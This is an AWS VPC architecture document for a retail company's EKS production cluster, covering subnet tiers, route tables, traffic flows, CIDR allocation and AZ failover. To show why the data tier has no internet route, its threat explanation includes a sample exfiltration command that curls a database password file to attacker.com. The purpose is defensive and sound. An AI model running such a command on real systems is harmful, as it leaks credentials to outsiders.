# VPC Architecture — RetailCorp Production (ap-south-1)

```
                                    ┌─────────────────────────────────────┐
                                    │             INTERNET                │
                                    └──────────────┬──────────────────────┘
                                                   │
                                    ┌──────────────▼──────────────────────┐
                                    │       INTERNET GATEWAY (IGW)        │
                                    │      retailcorp-prod-igw             │
                                    └──────┬──────────┬──────────┬────────┘
                                           │          │          │
                        ┌──────────────────▼──┐  ┌───▼──────────▼──┐
                        │                     │  │                  │
              ┌─────────▼─────────────────────▼──▼──────────────────▼─────────┐
              │                    VPC: 10.10.0.0/16                           │
              │            retailcorp-prod-vpc  |  ap-south-1 (Mumbai)        │
              │                                                                │
              │  ══════════════════════════════════════════════════════════   │
              │  ║          TIER 1 — PUBLIC SUBNETS                       ║   │
              │  ║  Purpose: ALBs (internet-facing), NAT Gateway EIPs     ║   │
              │  ║  Rule: NO pods, NO EKS nodes ever placed here          ║   │
              │  ══════════════════════════════════════════════════════════   │
              │                                                                │
              │  ┌───────────────────┐ ┌───────────────────┐ ┌─────────────────────┐  │
              │  │  PUBLIC-1a        │ │  PUBLIC-1b        │ │  PUBLIC-1c          │  │
              │  │  10.10.0.0/24     │ │  10.10.1.0/24     │ │  10.10.2.0/24       │  │
              │  │  ap-south-1a      │ │  ap-south-1b      │ │  ap-south-1c        │  │
              │  │                   │ │                   │ │                     │  │
              │  │  ┌─────────────┐  │ │  ┌─────────────┐ │ │  ┌───────────────┐  │  │
              │  │  │  NLB        │  │ │  │  NLB        │ │ │  │  NLB          │  │  │
              │  │  │  (Istio GW) │  │ │  │  (Istio GW) │ │ │  │  (Istio GW)   │  │  │
              │  │  └─────────────┘  │ │  └─────────────┘ │ │  └───────────────┘  │  │
              │  │  ┌─────────────┐  │ │  ┌─────────────┐ │ │  ┌───────────────┐  │  │
              │  │  │  ALB        │  │ │  │  ALB        │ │ │  │  ALB          │  │  │
              │  │  │(ArgoCD/Graf)│  │ │  │(ArgoCD/Graf)│ │ │  │(ArgoCD/Graf)  │  │  │
              │  │  └─────────────┘  │ │  └─────────────┘ │ │  └───────────────┘  │  │
              │  │  ┌─────────────┐  │ │  ┌─────────────┐ │ │  ┌───────────────┐  │  │
              │  │  │ NAT GW-1a   │  │ │  │ NAT GW-1b   │ │ │  │  NAT GW-1c    │  │  │
              │  │  │  EIP-1a     │  │ │  │  EIP-1b     │ │ │  │  EIP-1c       │  │  │
              │  │  └──────┬──────┘  │ │  └──────┬──────┘ │ │  └───────┬───────┘  │  │
              │  └─────────│─────────┘ └─────────│────────┘ └──────────│──────────┘  │
              │            │  outbound              │  outbound          │  outbound   │
              │            │  only                  │  only              │  only       │
              │            │  (private → internet)  │                    │             │
              │                                                                        │
              │  ══════════════════════════════════════════════════════════════════   │
              │  ║          TIER 2 — APP-PRIVATE SUBNETS                         ║   │
              │  ║  Purpose: EKS worker nodes + all 22 microservice pods          ║   │
              │  ║  Route: 0.0.0.0/0 → NAT GW in SAME AZ (per-AZ route table)   ║   │
              │  ══════════════════════════════════════════════════════════════════   │
              │                                                                        │
              │  ┌───────────────────────┐ ┌───────────────────────┐ ┌───────────────────────┐  │
              │  │  APP-1a               │ │  APP-1b               │ │  APP-1c               │  │
              │  │  10.10.10.0/22        │ │  10.10.20.0/22        │ │  10.10.30.0/22        │  │
              │  │  (1,024 IPs)          │ │  (1,024 IPs)          │ │  (1,024 IPs)          │  │
              │  │  ap-south-1a          │ │  ap-south-1b          │ │  ap-south-1c          │  │
              │  │                       │ │                       │ │                       │  │
              │  │  ┌──────────────────┐ │ │  ┌──────────────────┐ │ │  ┌──────────────────┐ │  │
              │  │  │ SYSTEM NODES     │ │ │  │ SYSTEM NODES     │ │ │  │ (Karpenter only) │ │  │
              │  │  │ 1× m6i.xlarge    │ │ │  │ 1× m6i.xlarge    │ │ │                    │ │  │
              │  │  │ • Karpenter      │ │ │  │ • CoreDNS        │ │ │                    │ │  │
              │  │  │ • istiod         │ │ │  │ • AWS LBC        │ │ │                    │ │  │
              │  │  │ • ArgoCD         │ │ │  │ • Prometheus     │ │ │                    │ │  │
              │  │  └──────────────────┘ │ │  └──────────────────┘ │ │                    │ │  │
              │  │  ┌──────────────────┐ │ │  ┌──────────────────┐ │ │  ┌──────────────────┐ │  │
              │  │  │ KARPENTER NODES  │ │ │  │ KARPENTER NODES  │ │ │  │ KARPENTER NODES  │ │  │
              │  │  │ m6i/c6i/m5/c5    │ │ │  │ m6i/c6i/m5/c5    │ │ │  │ m6i/c6i/m5/c5    │ │  │
              │  │  │ Spot+On-demand   │ │ │  │ Spot+On-demand   │ │ │  │ Spot+On-demand   │ │  │
              │  │  │                  │ │ │  │                  │ │ │  │                  │ │  │
              │  │  │ Pods (Istio ✓):  │ │ │  │ Pods (Istio ✓):  │ │ │  │ Pods (Istio ✓):  │ │  │
              │  │  │ • ui             │ │ │  │ • catalog        │ │ │  │ • search         │ │  │
              │  │  │ • cart           │ │ │  │ • payment        │ │ │  │ • order          │ │  │
              │  │  │ • checkout       │ │ │  │ • auth           │ │ │  │ • inventory      │ │  │
              │  │  │ • ...            │ │ │  │ • ...            │ │ │  │ • ...            │ │  │
              │  │  └──────────────────┘ │ │  └──────────────────┘ │ │  └──────────────────┘ │  │
              │  │                       │ │                       │ │                       │  │
              │  │  Tags:                │ │  Tags:                │ │  Tags:                │  │
              │  │  k8s.io/role/         │ │  k8s.io/role/         │ │  k8s.io/role/         │  │
              │  │    internal-elb=1     │ │    internal-elb=1     │ │    internal-elb=1     │  │
              │  │  karpenter.sh/        │ │  karpenter.sh/        │ │  karpenter.sh/        │  │
              │  │    discovery=cluster  │ │    discovery=cluster  │ │    discovery=cluster  │  │
              │  └───────────────────────┘ └───────────────────────┘ └───────────────────────┘  │
              │                                                                                   │
              │  ══════════════════════════════════════════════════════════════════════════════  │
              │  ║          TIER 3 — DATA-PRIVATE SUBNETS                                   ║  │
              │  ║  Purpose: RDS Aurora, ElastiCache Redis, MSK Kafka                        ║  │
              │  ║  Route: NO 0.0.0.0/0 route — zero outbound internet BY DESIGN            ║  │
              │  ║  Accepts: inbound from APP tier via Security Groups only                  ║  │
              │  ══════════════════════════════════════════════════════════════════════════════  │
              │                                                                                   │
              │  ┌───────────────────────┐ ┌───────────────────────┐ ┌───────────────────────┐   │
              │  │  DATA-1a              │ │  DATA-1b              │ │  DATA-1c              │   │
              │  │  10.10.100.0/24       │ │  10.10.101.0/24       │ │  10.10.102.0/24       │   │
              │  │  ap-south-1a          │ │  ap-south-1b          │ │  ap-south-1c          │   │
              │  │                       │ │                       │ │                       │   │
              │  │  ┌──────────────────┐ │ │  ┌──────────────────┐ │ │  ┌──────────────────┐ │   │
              │  │  │ Aurora MySQL      │ │ │  │ Aurora MySQL      │ │ │  │ Aurora MySQL      │ │   │
              │  │  │  (catalog, order) │ │ │  │  (write primary)  │ │ │  │  (read replica)   │ │   │
              │  │  └──────────────────┘ │ │  └──────────────────┘ │ │  └──────────────────┘ │   │
              │  │  ┌──────────────────┐ │ │  ┌──────────────────┐ │ │  ┌──────────────────┐ │   │
              │  │  │ ElastiCache Redis │ │ │  │ ElastiCache Redis │ │ │  │ ElastiCache Redis │ │   │
              │  │  │  (cart, sessions) │ │ │  │  (primary)        │ │ │  │  (replica)        │ │   │
              │  │  └──────────────────┘ │ │  └──────────────────┘ │ │  └──────────────────┘ │   │
              │  │  ┌──────────────────┐ │ │  ┌──────────────────┐ │ │  ┌──────────────────┐ │   │
              │  │  │ MSK Kafka         │ │ │  │ MSK Kafka         │ │ │  │ MSK Kafka         │ │   │
              │  │  │  (order events)   │ │ │  │  (broker-1)       │ │ │  │  (broker-2)       │ │   │
              │  │  └──────────────────┘ │ │  └──────────────────┘ │ │  └──────────────────┘ │   │
              │  └───────────────────────┘ └───────────────────────┘ └───────────────────────┘   │
              └────────────────────────────────────────────────────────────────────────────────────┘
```

---

## Route table summary

| Route table | Associated with | Destination | Target | Notes |
|---|---|---|---|---|
| `public-rt` (shared) | All 3 public subnets | `0.0.0.0/0` | IGW | Internet-bound traffic |
| `app-rt-1a` | APP subnet 1a | `0.0.0.0/0` | NAT GW-1a | Egress stays in AZ-1a |
| `app-rt-1b` | APP subnet 1b | `0.0.0.0/0` | NAT GW-1b | Egress stays in AZ-1b |
| `app-rt-1c` | APP subnet 1c | `0.0.0.0/0` | NAT GW-1c | Egress stays in AZ-1c |
| `data-rt` (shared) | All 3 data subnets | *(none)* | *(none)* | **No internet route** |

---

## Traffic flow: user request end-to-end

```
User browser
     │  HTTPS 443
     ▼
Route53 (retailcorp.in)
     │  resolves to NLB DNS
     ▼
NLB — internet-facing (PUBLIC subnet)
     │  TCP pass-through (L4 — TLS NOT terminated here)
     ▼
Istio IngressGateway pod (APP subnet)
     │  TLS terminated here — Istio manages the cert
     │  Matches Gateway + VirtualService rules
     ▼
ui pod (APP subnet) ◄─── Istio mTLS (sidecar-to-sidecar)
     │
     ├──► catalog-service pod  ◄─── Istio mTLS
     │         │
     │         └──► Aurora MySQL (DATA subnet) ← only inbound from APP SG
     │
     ├──► cart-service pod  ◄─── Istio mTLS
     │         │
     │         └──► ElastiCache Redis (DATA subnet)
     │
     └──► checkout-service pod ◄─── Istio mTLS
               │
               ├──► payment-service pod
               │         │
               │         └──► Razorpay API (outbound via NAT GW)
               │
               └──► order-service pod
                         │
                         └──► MSK Kafka (DATA subnet)
```

---

## Traffic flow: pod outbound (e.g. calling Razorpay API)

```
payment-service pod (APP subnet 10.10.20.x)
     │  packet: src=10.10.20.50, dst=api.razorpay.com
     ▼
app-rt-1b route table
     │  match: 0.0.0.0/0 → NAT GW-1b
     ▼
NAT Gateway-1b (PUBLIC subnet 10.10.1.x)
     │  SNAT: src IP replaced with EIP-1b
     ▼
Internet Gateway
     │
     ▼
api.razorpay.com
```

**Key point:** Razorpay only sees `EIP-1b`. Add this IP to Razorpay's IP allowlist.
The same EIP per AZ — `EIP-1a`, `EIP-1b`, `EIP-1c` — is what you give to any external
vendor that requires IP whitelisting.

---

## Why data tier has no internet route

```
Scenario: catalog-service pod is compromised via RCE exploit
Attacker tries: curl https://attacker.com/exfil --data @/secrets/db-password

Flow WITHOUT data tier isolation:
  compromised-pod → NAT GW → internet ✓  (data leaves your network)

Flow WITH data tier isolation (this design):
  Aurora MySQL is in DATA subnet
  DATA subnet route table has NO 0.0.0.0/0 route
  Aurora MySQL CANNOT initiate outbound connections
  Even if DB credentials are stolen, the attacker cannot pull data OUT
  through the database layer — they would need to compromise an APP pod
  and exfiltrate through the APP subnet (which IS logged via VPC Flow Logs)
```

---

## Subnet CIDR allocation at a glance

```
VPC: 10.10.0.0/16
│
├── PUBLIC tier
│   ├── 10.10.0.0/24   (ap-south-1a)   256 IPs
│   ├── 10.10.1.0/24   (ap-south-1b)   256 IPs
│   └── 10.10.2.0/24   (ap-south-1c)   256 IPs
│
├── APP tier
│   ├── 10.10.10.0/22  (ap-south-1a)  1,024 IPs
│   ├── 10.10.20.0/22  (ap-south-1b)  1,024 IPs
│   └── 10.10.30.0/22  (ap-south-1c)  1,024 IPs
│
└── DATA tier
    ├── 10.10.100.0/24 (ap-south-1a)   256 IPs
    ├── 10.10.101.0/24 (ap-south-1b)   256 IPs
    └── 10.10.102.0/24 (ap-south-1c)   256 IPs

Unused: 10.10.40–99.x, 10.10.103–255.x  ← reserved for future expansion
        (staging cluster, peered VPCs, Transit Gateway attachments)
```

---

## AZ failure scenario

```
ap-south-1b AZ goes down completely

PUBLIC-1b    → NLB routes traffic to 1a + 1c (cross-zone LB enabled)
NAT GW-1b    → DOWN — but APP-1b uses app-rt-1b which points to NAT GW-1b
APP-1b       → Pods are rescheduled by Karpenter onto APP-1a and APP-1c
               Karpenter sees Pending pods in 1b, provisions nodes in 1a/1c
               PodDisruptionBudgets ensure at least 1 pod stays running during drain
DATA-1b      → Aurora failover to 1a or 1c (Multi-AZ Aurora handles this automatically)
               Redis Cluster redirects reads/writes to replicas in 1a/1c

Result: temporary capacity reduction in AZ-1b, full recovery within 2-3 minutes
        No single point of failure — per-AZ NAT GWs contain the blast radius
```
